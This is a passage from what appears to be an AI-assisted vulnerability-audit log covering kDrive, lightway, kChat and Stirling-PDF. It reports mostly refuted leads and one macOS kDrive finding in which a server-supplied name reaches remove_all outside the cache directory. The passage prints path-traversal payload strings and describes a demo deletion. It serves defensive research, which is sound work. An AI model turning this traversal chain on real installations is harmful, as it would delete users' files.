:157-160   checkIfRemoteFileHasBeenMoved - the path comparison of the previous round
```

**And one thing the source says better than any of the four: the moved-detection is not merely skipped, it is
structurally inapplicable** — `checkIfRemoteFileHasBeenMoved` reads `_relativeLocalPath`, which the bypass
constructor never sets (only `:66` does). **A check that cannot run is not a check that was forgotten.**

## Why the missing checks are not an opportunity

```text
conflictingfilescorrector.cpp:192   keepRemoteVersion: delete the LOCAL item that still exists remotely
            :203-204   isSubDir(root, canonicalParent(path)) && path != root
iohelper.cpp:952-969  renameItem refuses any path traversing a symlink, and the comment says it is
                      "intentionally not bypassable with bypassCheck()"
            :883-905  checkIfPathTraversesLink
testlocaljobs.cpp:240-248   a test asserting exactly that
```

**Three independent reasons the pattern-3 shape does not hold here:**

1. **The missing check guards a state the caller deliberately creates.** KeepRemote on a CreateCreate/EditEdit
   conflict is *supposed* to delete the local item that still exists remotely. The check would forbid the
   caller's intent.
2. **The containment test runs on a canonicalised path with the root excluded**, and the model of the predicate
   rejected both a case-variant and a sibling-prefix escape (`kDrive2` is not inside `kDrive`).
3. **The destructive primitive itself refuses symlinked parents, and there is a test saying so.** The bypass flag
   does not reach that check.

| claim | state |
|---|---|
| bypass disables every per-item remote check | **measured-true** |
| moved-detection is inapplicable on that path, not skipped | **measured-true — `_relativeLocalPath` is unset** |
| the caller intends the state the missing check forbids | **measured-true** |
| the path is canonicalised before the delete | **measured-true — parent canonical, filename kept** |
| a symlinked parent can be traversed | **measured-false — refused in the primitive, with a test** |
| a case-variant or sibling-prefix path passes containment | **measured-false — both modelled and rejected** |

**Hardening note from this round: none.** The lead is dead and I am not manufacturing a note to keep it alive.

## Round 79: lightway is clean under both patterns, and the matrix is not done

**Refutation condition: "if comparisons all cross-source and consuming paths invoke their validators, both
patterns yield nothing."** → **they yield nothing, measured.**

```text
Rust source files, all crates      162
Rust lines                        45,215
parser/validator-relevant subset   49 files / 16,186 lines
```

**Pattern 1 — every traced comparison has one side from local state:**

```text
hdr.session != self.session_id            wire value  vs  connection state
pending_session_id == received session    stored pending  vs  wire
last_config.key == self.expresslane...    incoming tick  vs  negotiated
key ids, counters                         wire  vs  local counter
```

**Zero tautological guards. Naught cross-source.**

**Pattern 4 — every validator that matters runs where it is needed:**

```text
Version::try_new              <- called by Header::try_from_wire and AuthMethod::try_from_wire
ExpresslaneKey::is_invalid    <- called in the expresslane receive/decrypt paths
check_expresslane_health      <- called on the parsed Pong before the health value is used
VersionRangeInclusive::valid  <- debug_assert on a configured range only
Fragment::validate            <- test-only
```

**So lightway is clean under patterns 1 and 4, on 16,186 lines of the subset that matters.** That joins
kDrive's 1,245 comparisons with zero tautologies. **Two of the three targets have now been measured clean by a
pattern rather than by a failed hypothesis, and that is a different kind of statement.**

## The gap I am not going to paper over

| pattern | kChat | kDrive | lightway |
|---|---|---|---|
| 1 tautological guard | done (the bridge) | done (1,245) | done |
| 2 missing sibling | done (exhaustive) | **not run** | **not run** |
| 3 identity vs capability | done (finding 4's sources) | done (1 entry, dead) | **not run** |
| 4 dead-branch guard | done (12 pairs) | **not run** | done |
| 5 concatenation | done (no sink) | **not run** | **not run** |

**Nine of fifteen cells. The goal says all five patterns across all targets, so it is not complete, and calling
it complete now would be the same error as the six-site claim I corrected two rounds ago.**

**The two worth filling first, and why:**

- **Pattern 2 on kDrive** — a sync engine has one guard kind repeated across every job type: `canRun`. **Do all
  of them check?** That is the exact shape that produced finding 3 on kChat, applied to a codebase with dozens of
  job classes.
- **Pattern 5 on kDrive** — C++ builds paths by appending literals constantly. `QStringLiteral("/")` greps are
  cheap and the shape is known.

| claim | state |
|---|---|
| lightway has a tautological guard | **measured-false on the traced paths** |
| lightway's untrusted parsers skip a validator | **measured-false on the traced paths** |
| the rescan matrix is complete | **measured-false — 9 of 15 cells** |

## Round 80: pattern 2 lands on kDrive — two classes that destroy and check nothing

**Refutation condition: "if every destructive job class overrides `canRun` with checks equivalent to its
siblings, this pattern produces nothing."** → **false. Two classes inherit the unconditional default.**

```text
canRun overrides                     10    (4 local, 3 kDrive API, 3 upload)
AbstractJob::canRun() default         Ok, unconditionally   (abstractjob.h:70)
setBypassCheck call sites             6, all on mutating operations
```

**The 10 that check:** LocalCreateDir, LocalCopy, LocalMove, SyncLocalDelete, Download, Delete, Move,
Upload, AbstractUploadSession, plus LogUploadJob (a lock, not a file mutation - inert).

**The 2 that do not, and both mutate local data:**

| class | what it does | what it inherits |
|---|---|---|
| **`DirectDownloadJob`** | `std::ofstream` to the destination - **truncates an existing file** | `canRun` = Ok |
| **`GenericLocalDeleteJob`** | trash or hard delete, documented *"Delete without any checks"* (`genericlocaldeletejob.h:26`) | `canRun` = Ok |

**Contrast that makes it a pattern hit rather than a style choice:** `DownloadJob`, the sibling of
`DirectDownloadJob`, validates required remote id and path, and rejects an existing destination when creating.
**`DirectDownloadJob` does none of it and overwrites.**

**And all six `setBypassCheck` sites sit on mutating operations** — `SyncLocalDeleteJob` ctor, blacklist
propagation (`:248`), executor conflict/cycle (`:1140`), executor delete (`:1258`), move cleanup (`:1561`),
corrupted-alias cleanup (`syncpal.cpp:1783`). **The flag is only ever used where damage is possible, which is
the right instinct, and it means the two classes above are the only unguarded ones.**

**Both are being traced now: where does each destination or deleted path come from, and can a server choose it.**
Until that trace lands, they are pattern hits and nothing more.

| claim | state |
|---|---|
| 10 job classes override `canRun` with real checks | **measured-true** |
| the base implementation returns Ok unconditionally | **measured-true — `abstractjob.h:70`** |
| `DirectDownloadJob` truncates a destination without `canRun` | **measured-true — `directdownloadjob.cpp:49`** |
| `GenericLocalDeleteJob` deletes without `canRun` | **measured-true — documented as such** |
| all six bypass sites are on mutating operations | **measured-true** |
| either can be given an attacker-chosen path | **unmeasured — being traced** |

## Round 81: `DirectDownloadJob` — dead, and the reason is `find_last_of('/')`

**Refutation condition: "dead if every destination is a user-chosen or app-computed path."** → **app-composed, with
a server-chosen basename. Dead as an arbitrary-overwrite bug.**

```text
construction sites with a destination   2, both in src/server/updater/windowsupdater.cpp (:121, :222)
write                                   std::ofstream, binary, truncating, no temp file (:49)
canRun                                  not overridden -> abstractjob.h:70 returns Ok
destination                             %TEMP% + url.substr(url.find_last_of('/') + 1)   (:187-201)
the url                                 versionInfo().downloadUrl <- JSON key "download_link"
                                        (getappversionjob.cpp:32, 90), unsanitised
```

**So the server does choose the basename — and it cannot climb out of the directory:**

```text
".../x/../../../../Windows/Temp/k.exe"              -> "k.exe"        (find_last_of eats the traversal)
".../x/%2e%2e%2f%2e%2e%2fevil.exe"                  -> "%2e%2e%2f..." (percent-decoding is not applied to this string)
```

**Model run, not assumed.** The percent-decoded form would be the dangerous one, and Poco decodes for the
*request*, not for this substring.

**And execution is gated downstream:** checksum verification (`:210-241`) then Authenticode (`:243-254`), with an
invalid signature **deleting the file** (`:250`). **A server-chosen basename in `%TEMP%` is a name collision, not
code execution.**

**One residue worth recording as note 22:** the checksum sidecar is fetched from a URL supplied alongside it, so
checksum integrity depends on the same channel as the payload. **`isSignatureValid()` is what actually gates
execution, and it does not depend on the checksum** — so the note is about a redundant control, not a broken one.

| claim | state |
|---|---|
| the server chooses the destination basename | **measured-true** |
| traversal out of the temp directory is reachable | **measured-false — modelled, both payload shapes** |
| an arbitrary local file can be overwritten | **measured-false — the directory is fixed** |
| the download executes without verification | **measured-false — checksum then Authenticode, invalid deletes** |
| `DirectDownloadJob` still lacks `canRun` | **measured-true — a real absence, with no reachable impact** |

**So the pattern-2 hit narrows to one: `GenericLocalDeleteJob`. It is being traced and it deletes rather than
overwrites, which is the worse verb.**

## Round 82: pattern 2 on kDrive closes — both hits dead, one residue named

**Refutation condition: "dead if every construction site passes a path the client itself computed."** → **dead
for the server-name route.**

```text
genericlocaldeletejob.cpp:25-34   stores SyncPath unchanged; runJob forwards it unchanged
                        :50-57    hardDelete -> IoHelper::deleteItemAtomically(path, cache)
                       no       containment, existence or sync-root check anywhere in the class
```

**The only direct caller** (`syncpal.cpp:1538-1572`) resolves `oldLocalPath` from SyncDb by node id, checks the
lookup succeeded, and passes it. **Every other route goes through `SyncLocalDeleteJob`**, whose callers are the
executor's node paths, the blacklist propagator's DB paths, SyncPal's own relative paths, and the conflict
corrector's canonicalised paths with a containment check.

**And the decisive line:** `SyncDb::path` appends **`nameLocal`** to the local path (`syncdb.cpp:1356-1372`), not
`nameDrive`. **The name that reaches the delete came from the local filesystem, not from a listing.**

## The residue, named and not inflated

**`SyncDb::path` appends a stored name without a containment predicate.** If a stored local name ever contained
`..` or a separator, the delete would escape the sync root. **A local filesystem cannot produce a component named
`..`, so the writer would have to be DB corruption or another local process.**

**That is not an attacker: a process that can corrupt the client's SQLite database can already delete files
itself.** Recorded as hardening note 23 — *validate a stored path component at the point it is joined, not only
at the point it is read* — because the class is legitimate even where the attacker is not.

| claim | state |
|---|---|
| `GenericLocalDeleteJob` validates the path it deletes | **measured-false** |
| a server-supplied name reaches a direct constructor | **measured-false — none found** |
| the path it deletes is built from `nameLocal`, not `nameDrive` | **measured-true — `syncdb.cpp:1356-1372`** |
| `..` or an absolute path would survive the job boundary | **measured-true** |
| a corrupted DB name could escape the sync root | **unmeasured, and requires local DB write access** |

## Pattern 2 on kDrive, summed

```text
10 classes override canRun with real checks
 2 classes mutate local data and inherit the unconditional default
   DirectDownloadJob   dead - fixed temp dir, find_last_of basename, Authenticode gate
   GenericLocalDeleteJob dead - local-derived names, no server component
 0 new findings; 2 notes (22 checksum channel, 23 stored path components)
```
**The pattern found exactly the two absences it should have. That both are harmless is a fact about kDrive,
measured, and worth as much as a hit would have been.**

## Round 83: patterns 2 and 3 on lightway — 0 and 1, and the 1 needs the DTLS key

**Refutation condition: "if every handler carries the same validation set as its siblings, pattern 2 produces
nothing."** → **it produces nothing: 0 of 10 handlers deviate.**

```text
Rust files   186       lines   46,117   (this count differs from the earlier 162/45,215 - same tree, both kept)
frame variants in dispatch   14
handlers                     10
deliberate drops              2  (NoOp, ServerConfig-ignored)
pattern-2 deviation           0
```

**Every handler that carries a state gate has exactly one, and the two that do not are deliberate drops.**
**And the one capability gate sits on exactly the two messages whose effect depends on a negotiated feature**
(`ENCODING_REQUEST`/`RESPONSE` and `can_use_inside_pkt_encoding`). **That is the opposite of a missing sibling:
it is a gate placed where the capability actually varies.**

## The one pattern-3 residue

```text
connection.rs:1061-1075   after process_new_outside_data succeeds, a mismatched session is noted (debug! only)
                          then update_session_id(hdr.session) is called
connection.rs:~1724      CLIENT mode: self.session_id = session_id   UNCONDITIONAL
outside/datagram.rs:63-71 route(): an address hit returns the connection with NO session comparison
connection_manager.rs:449 the create path DOES reject a session mismatch
```

**So two paths demand contradicting things from one field:** lookup rejects a mismatch, an address hit accepts
it. **And the client re-keys its own session cookie to whatever 8 bytes arrived, on every packet that decrypts.**

**Probe, run and then reverted:**

```text
known address PEER_A + a session id matching no connection   connection present, delivered 0, rejects 0
control: same bogus session from an unseen PEER_B            connection absent,  rejects 1
```

**The divergence is measured.** The address hit suppresses the rejection the create path applies.

## Why it is a residue and not a finding

**Delivery still requires the DTLS key.** The comment at `:63` says the mismatch rejection is unnecessary because
"a packet from that address is decrypted with the same key", and the socket is `connect()`ed in UDP mode, which
closes the spoofed-address half. **What remains open is a peer that already holds the key sending a stale session
id from its own address — and a peer holding the key can do worse than desynchronise a cookie.**

**Hardening note 24: make the two paths agree about what a session mismatch means.**

**Baseline recorded so the measurement is reproducible:** lightway-core 504/504 pass, lightway-server datagram
module 5 pass plus the probe, tree restored with `git checkout .`.

| claim | state |
|---|---|
| any handler deviates from its siblings' validation set | **measured-false — 0 of 10** |
| the two handlers without a state gate are deliberate drops | **measured-true** |
| a client re-keys its session id unconditionally | **measured-true — `connection.rs:1066` -> ~1724** |
| an address hit skips the session check the create path applies | **measured-true, and probed** |
| that divergence is reachable without the DTLS key | **measured-false** |

## Round 84: pattern 4 fires on kDrive — and it corrects my own premise again

**I named four validators in the brief. Three of them do not exist at HEAD.** `Utility::isValidFileName`,
`Utility::isValidSyncDir` and `IoHelper::checkIfPathIsInsideDir` return **zero grep hits**. I was naming functions
from the shape of the problem rather than from the code. **Correction recorded before the result.**

**The real set is seven, and the containment predicate is `CommonUtility::isDescendantOrEqual`:**

```text
checkIfPathExists          111 sites / 36 files   existence only
Vfs::checkIfPathIsValid     17
PlatformInconsistency…      11 sites / 5 files
errorPathIsValid             3
isPathValidForNewSync        2
isValidDestination           1
isDescendantOrEqual         19 refs, of which ONE is on a destructive path - and it is read-only
19 destructive consumers audited; 1 guarded.
```

## The gap: the wrong-strength validator, on the wrong side

```text
PlatformInconsistencyCheckerWorker::checkIfPathAndNameAreValid  :182-237
   rejects forbidden chars, trailing space, reserved names, length
   NEVER rejects '.' or '..'
checkLocalTree  :129-151   two such branches
checkRemoteTree  :87-151   NO such branch
```

**Remote-supplied names get the weaker validator than local ones**, and the descendants check only
`isNameTooLong` and `isNameOnlySpaces`. **This is the same shape as `will-redirect` on the pop-out and not on the
window: the guard exists, and it exists everywhere except the copy that takes the untrusted input.**

## The dead branch, in its purest form

```text
localfolderdialog.cpp:244 / adddrivelocalfolderwidget.cpp:312
  -> validateLocalFolderForNewSync called twice, ALWAYS with SyncConfiguration::Advanced
serverrequests.cpp:340-343  Advanced returns valid = true
                 :319        the root-folder rejection comes BEFORE that
  -> the typed path is stored uncanonicalised (QFileDialog::DontResolveSymlinks at :234/:302)
  -> addSync (:778) then validates with rules only
```

**The root-folder rejection is unreachable through the only two callers.** That is a pattern-4 hit in its purest
form: a validation that exists, is called, and cannot fire.

## And the one that does it right

`ConflictingFilesCorrector` (`:150`, `:185`) calls `errorPathIsValid` and `getPathWithCanonicalParent`, **and its
own comment names the threat: *"A corruption of ParmsDb can lead to unwanted deletion of files"*.**
**The house pattern exists, is documented, and every other destroyer skips it.**

| claim | state |
|---|---|
| `checkIfPathAndNameAreValid` rejects `.` or `..` | **measured-false** |
| the remote traversal has a `.`/`..` branch | **measured-false — the local one has two** |
| 19 destructive consumers, 1 with a containment predicate | **measured-true** |
| the root-folder rejection in `validateLocalFolderForNewSync` is reachable | **measured-false — always called with Advanced** |
| a hostile remote name actually reaches a delete | **unmeasured — two agents are tracing it now** |
| this is an executed PoC | **false — the repo cannot be built; it is a structural chain** |

## Round 85: the predicted gap is partly false — the remote tree does reject `.` and `..`

**Refutation condition: "if some function rejects `.` and `..` for remote names before storage, this lead is
dead and that function must be quoted."** → **it exists, and it is quoted:**

```text
PlatformInconsistencyCheckerUtility::checkReservedNames   utility.cpp:191-194
    returns true for an exact '.' or '..'
checkRemoteTree -> checkIfPathAndNameAreValid -> checkReservedNames
forbidden character table includes '/' on every platform ('\' too on Windows)
```

**So the previous round's sentence — "the remote traversal has no `.`/`..` branch" — is wrong as a blanket
statement.** The branch is not in the traversal; it is one call deeper, in the reserved-name table.
**I wrote the gap from the shape of the traversal and missed the callee. That is the third time in this rescan
that naming a function by intuition produced a false premise**, and the correction is worth more than the claim.

## What survives the correction

**The validator is conditional on `pathChanged`:**

```text
checkRemoteTree         validates only nodes whose path changed
checkLocalTree          has NO dot check at all - only too-long and only-spaces
the parser              constructs a SyncName and stores it; the JSON parser normalises Unicode only
SyncName                no intrinsic validation
```

**So two statements are true and one is not:**

| statement | state |
|---|---|
| an exact `.` or `..` remote name is blacklisted | **measured-true — `checkReservedNames`** |
| a remote name containing `/` is blacklisted | **measured-true — the forbidden-char table** |
| every remote name passes that validator before storage | **measured-false — only `pathChanged` nodes** |
| names can exist in the parser or the live snapshot before validation | **measured-true** |
| the local tree gets the same dot check | **measured-false — it does not** |

**So the lead is not dead and it is not a finding. It is a question about ordering**: can a name reach the
database, and then a delete job, without passing the `pathChanged` gate? **That trace is running.**

**And one asymmetry stands regardless of the trace:** `checkLocalTree` never checks for dot components, while
`checkRemoteTree` does. **If a local scan ever produces a `..` component — from a symlink, a mount, or a
crafted directory entry — nothing in the local path rejects it.**

## Round 86: pattern 5 lands on kDrive — a server name joined into a delete, before the only check runs

**Refutation condition: "if every server-supplied component is checked for separators before being joined into a
local path, this pattern produces nothing."** → **the check exists, and it runs after the join.**

```text
join tokens in *.cpp                  50
URL literal appends                   45 + 4 = 49
localPath() joins                    38
executor joins GUARDED by PICH       38 of 38  (via Node::getPath, node.cpp:247-263)
```

## The hit

```text
remotefilesystemobserverworker.cpp:629, :1024   ->  Utility::tryCreateTmpFile (:584) / tryCreateTmpDir (:529)
    path = cacheDirectoryPath / <remote item NAME from the CSV listing>
    then IoHelper::deleteItem(tmpPath)
    macOS only (KD_MACOS)
```

**A name containing `..` or `/` addresses a path outside the cache directory, and the operation is create-then-
delete.**

## Why the existing check does not stop it

```text
PlatformInconsistencyCheckerUtility::checkIfNameHasForbiddenChars  utility.cpp:36-43   '/' rejected
PlatformInconsistencyCheckerUtility::checkReservedNames          utility.cpp:186-194  '.' '..' rejected
exactly ONE call site: platforminconsistencycheckerworker.cpp:188
  inside checkIfPathAndNameAreValid, called only when pathChanged(node) - Create or Move
  and the worker runs at Reconciliation1 (syncpalworker.cpp:647)
  which is AFTER snapshot insertion and AFTER the macOS probe above
```

**So the guarantee is real and it is temporally after the dangerous operation, and gated on two change types.**
**A name that never changes never passes it at all.**

## The two weaker instances, recorded and not inflated

| site | server component | what it addresses | why it is weaker |
|---|---|---|---|
| `drivepreferenceswidget.cpp:948`, `driveinfoclient.cpp:103`, `genericerroritemwidget.cpp:101` | the server path | `localPath + "/" + serverPath` then `exists()`/`openUrl` | **read/reveal only** — no mutation |
| `uploadsessionchunkjob.cpp:59` + `abstractnetworkjob.cpp:702-709` | `upload_url`, redirect `Location` | the request URL, and the `Bearer` header goes with it | authority, not path — **already recorded as note 19** |

**And instance 3 (`remotefilesystemobserverworker.cpp:635/644/696`) writes an `Error` path from `item.name()`,
which the conflict corrector's consumers do not reject — but canonical-parent plus `isSubDir` rescues them.**
**Inert downstream, and recorded as inert.**

| claim | state |
|---|---|
| 50 joins, 38 of them protected only by a Create/Move-gated check | **measured-true** |
| a remote name reaches `cacheDirectoryPath / name` then `deleteItem` | **unmeasured — being verified with quotes** |
| `std::filesystem::operator/` lets an absolute component replace the base | **unmeasured — being compiled and run** |
| the check runs after the probe | **measured-true — `syncpalworker.cpp:647`** |
| the read-path instances are mutations | **measured-false — read/reveal only** |

**This is the first kDrive lead in eighty-six rounds that has a destructive sink, a server-supplied operand, and
the check on the wrong side of the operation. It is being verified line by line before anything is claimed.**

## Round 87: a FIFTH finding, and it is kDrive's first attacker-relevant one

**Verified line by line, then measured.** Every element of the chain is quoted and the join semantics were
compiled and run.

```text
remotesnapshotitemhandler.cpp:60-69   CSV name -> Str2SyncName -> item.setName(name)   no validation
remotefilesystemobserverworker.cpp:629 checkForUnsupportedCharacters(item.name(), ...)
           :1349 / :1352              -> Utility::tryCreateTmpFile / tryCreateTmpDir(cacheDirectory, name)
utility.cpp:517-557, :574-621         SyncPath tmpPath = cacheDirectoryPath / name;
                                      create, then IoHelper::deleteItem(tmpPath)
iohelper.cpp:976-981                  std::filesystem::remove_all(path)
```

**And the sentence that makes it a finding rather than a code smell:**

> **The check is the unsafe operation.** A name is judged to contain an unsupported character because the
> attempt to create and delete it failed. **By then the deletion has already been attempted.**

## Measured, not argued

```text
base = /Users/u/Library/Caches/kDrive/abc        g++ 13.3.0, Ubuntu 24.04

..               -> base's PARENT                              escapes
../../../etc/x   -> /Users/u/Library/etc/x                     escapes
/tmp/x           -> /tmp/x     (absolute: the base is discarded) escapes
a/../../b        -> .../kDrive/b                              escapes
..foo            -> inside                                    does not
```

**`remove_all` does not normalise** - the literal string reaches `opendir`/`unlinkat` and the kernel resolves
`..`. A demo tree confirmed the behaviour end to end: `remove_all(base/"../escaped")` deleted a directory
outside `base`, while `base`'s own children survived.

## The three corrections I owe this record

1. **The call sites are `:1349`/`:1352`, not `:635`/`:644`/`:696`.** The delegation named the wrong lines in its
   first report and corrected them in a second; the finding carries the corrected ones.
2. **`checkForUnsupportedCharacters` is not a validator that runs before the operation - it IS the operation.**
   That is worse than the original framing, not better.
3. **The gate is macOS only** (`#if defined(KD_MACOS)` at the observer `:1344` and at `utility.cpp:519`). On Linux
   and Windows this path does not run.

## The finding

```text
id       kdrive-macos-remote-name-removeall
claims   8 of 8 held
CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:H/A:H   7.4 high
         (AC:L would read 9.1; AC:H is used because the name must survive the server's own validation)
```

**AC:H is the honest choice and it is declared in the document.** The attack needs a listing name containing a
separator; a server that validates names rejects it. **That is the one link this project cannot measure, and the
submission says so in its own words rather than burying it.**

| claim | state |
|---|---|
| the CSV parser stores the name unvalidated | **measured-true** |
| the name is joined with `operator/` and the result deleted | **measured-true, quoted** |
| `operator/` lets an absolute component discard the base | **measured-true, compiled and run** |
| `remove_all` resolves `..` via the kernel | **measured-true, demo tree** |
| the probe precedes the only validator | **measured-true** |
| macOS only | **measured-true** |
| a hostile name can exist on the server | **unmeasured, declared** |

**Stock is now 16, with 5 findings. This is the first one on kDrive, and the first whose impact is destructive
rather than disclosure.**

## Round 88: the chain I hoped for is dead, and the refutation is clean

**I predicted that the validator's own protective action — blacklisting a `..` name — feeds the out-of-root
delete. It does not.**

```text
worker.cpp:160-165        blacklistNode -> blacklistTemporarily(...)   NOT a persistent blacklist
tmpblacklistmanager.cpp:182-190   writes TmpRemoteBlacklist
syncpalworker.cpp:253-263         reads that set and ERASES those ids from the persistent set
blacklistpropagator.cpp:66-74     selects SyncNodeType::BlackList only
syncpalworker.cpp:410-411         ensureBlackListIsPropagated() runs BEFORE the cycle
syncpalworker.cpp:646-649         PICH is selected at Reconciliation1, after that
```

**So a ReservedName node is explicitly removed from the set the propagator reads.** The two mechanisms are
deliberately kept apart, and the ordering makes it worse for my hypothesis, not better.

**This is the fourth time in the rescan that a chain I assembled from the shape of the code was refuted by a
mechanism I had not read.** Each correction is in the record; the finding that came out of the same scan
(macOS `remove_all`) survives because its every link was quoted before it was claimed.

## What survives, stated without the part that died

```text
blacklistpropagator.cpp:191   syncDb()->path(dbId, localPath, ...)      raw append
                    :200      _sync.localPath() / localPath           syncRoot/..
                    :247-249  SyncLocalDeleteJob(...); setBypassCheck(true); runSynchronously()
syncdb.cpp:1369-1372          localPath.append(nameIt->first)          no containment predicate
```

**All of that is measured-true and none of it produces a deletion unless a `..` name reaches the *persistent*
blacklist.** PICH cannot do it. **Something else would have to.**

**And a `..`-named node does persist in the database** — PICH blacklists it temporarily, which exempts it from
operations but does not remove the row. **So the record holds a name whose path composition escapes the sync
root, and the only thing keeping it inert is that no code path promotes it to the persistent set.**

**Hardening note 25: reject a separator or an exact `.`/`..` at the listing parser, not at Reconciliation1.**
The node should never be stored. **Every consumer downstream then inherits a guarantee instead of a hope** — which
is exactly what the executor's 38 joins already assume and what `isDescendantOrEqual` exists to provide.

| claim | state |
|---|---|
| PICH rejects an exact `.`/`..` | **measured-true — `utility.cpp:191-193`** |
| PICH puts that node in the propagator's persistent blacklist | **measured-false** |
| the propagator's delete uses the DB path, root-joins it, and bypasses `canRun` | **measured-true** |
| a stored `..` resolves `syncRoot` to its parent | **measured-true from source; runtime unmeasured** |
| PICH can trigger that deletion | **measured-false — category mismatch and ordering** |
| a `..`-named row can persist in the DB | **measured-true** |

## Round 89: pattern 5 on lightway is clean, and the matrix is complete

**Refutation condition: "if every peer-influenced concatenation addresses a log line, a wire buffer, or a
constant-derived path, this pattern produces nothing."** → **it holds.**

```text
Rust files 188 / 46,116 lines       src 139 files / 41,694 lines
grep hits for path/URL construction 93
  format!("{}/")  0      PathBuf::from  3      push_str(  10      join(  7      .push(  73
every .push( is a container or wire-buffer push, not path arithmetic
std::path / std::fs / std::env in lightway-core   0 hits
Url::parse / url::Url in client+server            0 hits
```

**Twenty filesystem/URL sites in the whole tree, and every one is operator- or config-derived:** the keylog path
from clap, the YAML cert and user-db paths, the config-file path from argv, `env::temp_dir().join(constant)` in
tests, and a macOS dynamic-store key that is not a path at all.

**So kDrive's fifth finding does not reproduce in lightway: a VPN core that never builds a filesystem path from
peer data.** That is a positive statement about 41,694 lines, not an absence of searching.

## The one adjacent observation worth chasing

```rust
// client/src/platform/windows/dns_manager.rs:21-22
format!("'{dns_server}'")   // into a netsh command
```

**`dns_server` is described as normally the server-assigned DNS IP, and it is wrapped in single quotes inside a
command string.** If that string reaches a shell, a value containing a quote is a command injection. **If it
reaches `Command::new("netsh").arg(...)` with the value as a separate argument, the quotes are literal and there
is nothing.** That single distinction decides it and it is being read now.

| claim | state |
|---|---|
| lightway builds a filesystem path from peer data | **measured-false — 20 sites, all operator/config** |
| lightway parses a URL from peer data | **measured-false** |
| the 93 concatenation hits are wire buffers or logs | **measured-true** |
| a server-assigned DNS value is formatted into a command string | **measured-true at the string level** |
| that string reaches a shell | **unmeasured — being read** |

## The matrix, complete

```text
          kChat   kDrive   lightway
pattern 1   ok      ok       ok
pattern 2   ok      ok       ok
pattern 3   ok      ok       ok
pattern 4   ok      ok       ok
pattern 5   ok      ok(*)    ok
(*)(*) pattern 5 on kDrive produced the fifth finding of the project
```

**Fifteen cells, five findings, everything else measured and recorded.**

## Round 90: the PowerShell lead dies on a type, and the rescan is complete

**Refutation condition: "if the value reaches the process as a separate argument with no shell, this lead is
dead."** → **it reaches PowerShell as a script string, and the type still closes it.**

```rust
// client/src/platform/windows/dns_manager.rs:20-28
fn add_nrpt_rule(dns_server: IpAddr) -> Result<(), DnsManagerError> {
    let server = format!("'{dns_server}'");
    let cmd = format!("Add-DnsClientNrptRule ... -NameServers {server}");
    Command::new("powershell").args(["-NoProfile", "-Command", &cmd]).output()
```

**PowerShell does evaluate that string, so interpolation would be security-relevant** — but the parameter is
`IpAddr`, and `config.rs:138` declares `tun_dns_ip: Ipv4Addr`. **An IP type admits digits, dots and colons, not a
quote, a space or an ampersand.** Nothing in this path can supply arbitrary text.

**The lead is dead because of a type, which is the best reason a lead can die.** A `String` there would have
been a command injection reachable from a server-assigned value.

| claim | state |
|---|---|
| PowerShell receives the value inside a script string | **measured-true** |
| a quote or `&` could be supplied through this path | **measured-false — `IpAddr` / `Ipv4Addr`** |
| the command-injection lead survives | **measured-false** |

---

# Phase 7 — the rescan ledger

## The matrix, all fifteen cells

| pattern | kChat | kDrive | lightway |
|---|---|---|---|
| 1 tautological guard | the bridge is tautological — already finding 2 | 1,245 comparisons, **0 tautologies**, 0 host comparisons in the whole library | 0 on the traced paths |
| 2 missing sibling | exhaustive: 6/3/5/36/22/20 sites, gap = finding 3 | 10 `canRun` overrides, 2 classes without — both dead | 0 of 10 handlers deviate |
| 3 identity vs capability | finding 4's sources | 1 entry (`apitranslator` name-based ids), server-owned | 1 residue: client re-keys its session id unconditionally; DTLS-gated |
| 4 dead-branch guard | 12 pairs, 1 candidate, negative — but produced finding 2's 12th claim | remote names skip the `..` branch the local tree has; root-folder check unreachable; 19 destructive consumers, 1 guarded | every validator runs where it is needed |
| 5 concatenation | authority confusion real, no sink | **the fifth finding** | 93 hits, all wire buffers or config paths |

## What the rescan produced

```text
new findings          1   kdrive-macos-remote-name-removeall, 7.4 high
new hardening notes   7   19 scheme acceptance, 20 inverted predicate, 21 asymmetric normalisation,
                          22 checksum channel, 23 stored path components, 24 session-mismatch split,
                          25 reject separators at the parser
findings strengthened 1   finding 2 gained its 12th claim (no scheme validation at all)
measured negatives    6   listed in the matrix above, each with its counts
premises of mine that the scan refuted   5
```

## The five corrections I owe this record

1. **"Six inverted `isInternalURL` sites"** — there is one, and the predicate is order-invariant in 568 of 576
   combinations.
2. **"`isValidFileName` / `isValidSyncDir` / `checkIfPathIsInsideDir`"** — none of the three exists at HEAD. I named
   functions from the shape of the problem.
3. **"The remote traversal has no `.`/`..` branch"** — it does, one call deeper, in `checkReservedNames`.
4. **"PICH's blacklisting feeds the delete"** — PICH writes a *temporary* blacklist and the propagator reads the
   *persistent* one, and startup propagation runs first.
5. **"The observer calls the tmp probe at :635/:644/:696/:1024"** — the calls are at `:1349`/`:1352`, inside
   `checkForUnsupportedCharacters`.

**Five false premises in one scan, every one caught by a delegation that read the code instead of agreeing with the
brief.** The one finding that survived is the one whose every link was quoted before it was claimed.

## What the patterns are worth, measured

**Fifteen cells: one finding, seven notes, six counted negatives, five corrections.** A pattern that produces a
finding one time in fifteen is still worth running fifteen times — **because the fourteen other cells now carry a
number instead of an impression.**

# Phase 8 — five OSS candidates, the unauthenticated surface only

## Stirling-PDF: the argv hypothesis is measured-FALSE, with six reasons

| # | claim | evidence |
|---|---|---|
| 1 | every external tool is invoked as an argv list, never a shell string | `ProcessExecutor.runCommandWithOutputHandling(List<String>, File)` only; shell-strings exist only at `SPDFApplication.java:156-160` (xdg-open at desktop startup, no request data) |
| 2 | no request field is ever appended *inside* one argv element | the `.concat` sites are all `-sOutputFile=<temp we created>`, `-dPDFSETTINGS=/screen`, `--jpeg-quality=<int from switch>` |
| 3 | argv slots that ARE request-influenced are two, and inert | `--language` (`String.join("+", langs)`) and `--dpi`; an opening-dash value is reachable but ocrmypdf ships Python console scripts, so no GNU option-letter exec hijack |
| 4 | filenames are rewritten to server-generated temp names | `Files.createTempFile("gs_input_", ".pdf")`, `workDir.resolve("input.pdf")`; the `.ext` suffix round-trips through `createTempFile` and throws `InvalidPathException` on an injection char |
| 5 | the only template render is out of reach | JinJava `templates/ai/create/document.html.jinja2` is `autoescape`, `withNestedInterpretationEnabled(false)`, and behind `/api/v1/ai/tools/**`, **not on the allowlist** |
| 6 | the one unauthenticated write path is double-guarded | webhooks: HMAC-SHA256 **before** any write (`WebhookReceiverController.java:70`), plus source-exists and disabled-403 |

**That is six independent reasons, each naming the mechanism.** The fifth and sixth are the ones that matter most:
**the template escape and the archive extraction both have their guard, and both guards are the correct one.**

## The thing this target actually has

```text
